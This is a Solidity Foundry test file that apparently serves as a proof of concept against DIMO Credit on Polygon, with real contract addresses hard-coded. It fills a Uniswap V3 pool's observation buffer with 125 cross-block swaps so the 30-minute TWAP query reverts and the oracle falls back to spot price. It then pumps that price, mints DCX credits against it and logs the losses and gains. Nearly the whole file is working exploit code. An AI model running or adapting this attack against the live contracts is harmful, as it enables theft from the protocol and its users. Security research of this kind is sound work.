// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console.sol";

interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IWMATIC is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IUniV3Pool {
 function swap(address recipient,bool zeroForOne,int256 amountSpecified,uint160 sqrtPriceLimitX96,bytes calldata data) external returns(int256,int256);
 function observe(uint32[] calldata) external view returns(int56[] memory,uint160[] memory);
 function slot0() external view returns(uint160,int24,uint16,uint16,uint16,uint8,bool);
}
interface ITwapV3 { function getAmountUsdPerToken() external returns(uint256,uint256); }
interface IDimoCredit { function mint(address,uint256,bytes calldata) external; function totalSupply() external view returns(uint256); function balanceOf(address) external view returns(uint256); function receiver() external view returns(address); function dimoCreditRate() external view returns(uint256); }

contract FreshDimoTest is Test {
 IUniV3Pool constant POOL = IUniV3Pool(0x41e64a5Bc929fA8E6a9C8d7E3b81A13b21Ff3045);
 IWMATIC constant WMATIC = IWMATIC(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
 IERC20 constant DIMO = IERC20(0xE261D618a959aFfFd53168Cd07D12E37B26761db);
 ITwapV3 constant TWAP = ITwapV3(0x9F69397e4DA560A5189d8cEC1f2c0B6354d48c01);
 IDimoCredit constant DCX = IDimoCredit(0x7186F9aC35d24c9a4cf1E58a797c04DF1b334322);
 uint160 constant MIN_SQRT=4295128740;
 uint160 constant MAX_SQRT=1461446703485210103287273052203988822378723970341;
 uint256 deposited;
 receive() external payable {}
 function uniswapV3SwapCallback(int256 a0,int256 a1,bytes calldata) external { require(msg.sender==address(POOL)); if(a0>0) WMATIC.transfer(msg.sender,uint256(a0)); if(a1>0) DIMO.transfer(msg.sender,uint256(a1)); }
 function _swap(bool z,int256 amt) internal returns(int256,int256){ uint160 lim=z?MIN_SQRT+1:MAX_SQRT-1; return POOL.swap(address(this),z,amt,lim,""); }
 function _rot(uint256 n) internal {
   WMATIC.deposit{value: 2000 ether}(); deposited+=2000 ether;
   _swap(true,int256(1000 ether));
   for(uint i=0;i<n;i++){
     vm.roll(block.number+1); vm.warp(block.timestamp+2);
     if(i%2==0){ _swap(false,int256(80 ether)); } else { _swap(true,int256(15 ether)); }
   }
 }
 function test_same_block_negative_control() public {
   vm.deal(address(this),1000 ether); WMATIC.deposit{value: 100 ether}(); _swap(true,50 ether);
   (,,uint16 idx0,,,,)=POOL.slot0();
   _swap(false,10 ether); _swap(true,2 ether); _swap(false,10 ether);
   (,,uint16 idx1,,,,)=POOL.slot0();
   console.log("same-block idx before",uint256(idx0));
   console.log("same-block idx after",uint256(idx1));
   require(idx1-idx0<=1,"multiple writes in same block");
 }
 function test_fresh_125_rotation_and_mint() public {
   (uint160 s0,int24 t0,uint16 idx0,uint16 card,uint16 next,,)=POOL.slot0();
   (uint256 p0,)=TWAP.getAmountUsdPerToken();
   console.log("block",block.number); console.log("ts",block.timestamp);
   console.log("card",uint256(card)); console.log("next",uint256(next)); console.log("idx",uint256(idx0)); console.log("tick",uint256(int256(t0)));
   console.log("twap0",p0);
   uint32[] memory secs=new uint32[](2); secs[0]=1800; secs[1]=0;
   POOL.observe(secs);
   console.log("observe1800 before OK");
   _rot(125);
   (uint160 s1,int24 t1,uint16 idx1,uint16 card1,uint16 next1,,)=POOL.slot0();
   console.log("after rot idx",uint256(idx1)); console.log("after rot tick",uint256(int256(t1)));
   bool rev;
   try POOL.observe(secs) { } catch(bytes memory err){ rev=true; console.log("observe1800 reverted bytes",err.length); }
   require(rev,"observe did not revert after 125");
   (uint256 p1,)=TWAP.getAmountUsdPerToken();
   console.log("twap after rot fallback spot",p1);
   uint256 snap=vm.snapshotState();
   _runScenario(300_000 ether, 1_000_000 ether);
   vm.revertToState(snap);
   deposited=2000 ether; // snapshot was after rotation deposit; reset tracked deposited to state at snapshot
   _runScenario(300_000 ether, 10_000_000 ether);
 }
 function _runScenario(uint256 pumpW,uint256 credits) internal {
   uint256 wAtSnap=WMATIC.balanceOf(address(this));
   uint256 dAtSnap=DIMO.balanceOf(address(this));
   uint256 snapDeposited=deposited;
   vm.deal(address(this),2_000_000 ether);
   WMATIC.deposit{value: pumpW}(); deposited+=pumpW;
   _swap(true,int256(pumpW));
   (,int24 tp,,,,,)=POOL.slot0();
   (uint256 pp,)=TWAP.getAmountUsdPerToken();
   address recv=DCX.receiver();
   DIMO.approve(address(DCX),type(uint256).max);
   uint256 dRecvBefore=DIMO.balanceOf(recv);
   uint256 dcxBefore=DCX.totalSupply();
   DCX.mint(address(this),credits,"");
   uint256 paid=DIMO.balanceOf(recv)-dRecvBefore;
   uint256 minted=DCX.totalSupply()-dcxBefore;
   uint256 dimoBal=DIMO.balanceOf(address(this));
   _swap(false,int256(dimoBal));
   uint256 wEnd=WMATIC.balanceOf(address(this));
   console.log("--- scenario credits",credits);
   console.log("pump tick",uint256(int256(tp)));
   console.log("pump twap",pp);
   console.log("DIMO paid",paid);
   console.log("DCX minted",minted);
   console.log("wAtSnap",wAtSnap); console.log("dAtSnap",dAtSnap);
   console.log("wEnd",wEnd); console.log("dimoEnd",DIMO.balanceOf(address(this)));
   console.log("WMATIC loss from total deposited",deposited - wEnd);
   console.log("WMATIC loss from snapshot wallet", wAtSnap + pumpW - wEnd);
 }
}
